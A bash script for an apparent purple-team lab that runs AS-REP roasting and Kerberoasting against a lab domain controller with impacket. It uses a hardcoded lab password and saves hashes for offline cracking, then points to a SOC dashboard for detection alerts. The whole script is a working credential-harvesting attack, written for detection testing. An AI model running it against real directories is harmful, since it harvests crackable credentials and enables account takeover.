#!/bin/bash
set -e

DC_IP="172.20.20.10"
DOMAIN="PURPLE.LAB"

echo "========================================================================"
echo " [SCENARIO 2] Active Directory Credential Harvest (Roasting Suite)"
echo " MITRE ATT&CK: T1558.004 (AS-REP Roasting) & T1558.003 (Kerberoasting)"
echo "========================================================================"

echo "[*] Step 1: Performing AS-REP Roasting against domain $DOMAIN..."
echo "[*] Querying users with DONT_REQ_PREAUTH bit enabled without sending credentials..."
python3 -m impacket.examples.GetNPUsers \
    "$DOMAIN/" \
    -usersfile /workspace/attacks/userlist.txt \
    -format hashcat \
    -outputfile /workspace/asrep_hashes.txt \
    -dc-ip $DC_IP \
    -no-pass || true

if [ -s /workspace/asrep_hashes.txt ]; then
    echo -e "\n[+] SUCCESS: AS-REP Roast Hash Captured for offline cracking:"
    head -n 2 /workspace/asrep_hashes.txt
fi

echo ""
echo "[*] Step 2: Performing Kerberoasting against registered Service Principal Names (SPN)..."
echo "[*] Requesting Kerberos TGS-REQ ticket for svc_sql..."
python3 -m impacket.examples.GetUserSPNs \
    "$DOMAIN/jdoe:Summer2026!" \
    -request \
    -dc-ip $DC_IP \
    -outputfile /workspace/kerberoast_hashes.txt || true

if [ -s /workspace/kerberoast_hashes.txt ]; then
    echo -e "\n[+] SUCCESS: Kerberoast Hash Captured for svc_sql:"
    head -n 2 /workspace/kerberoast_hashes.txt
fi

echo ""
echo "[+] Scenario 2 Complete. Check Blue SOC Dashboard (:8443) for Kerberos abuse alerts!"
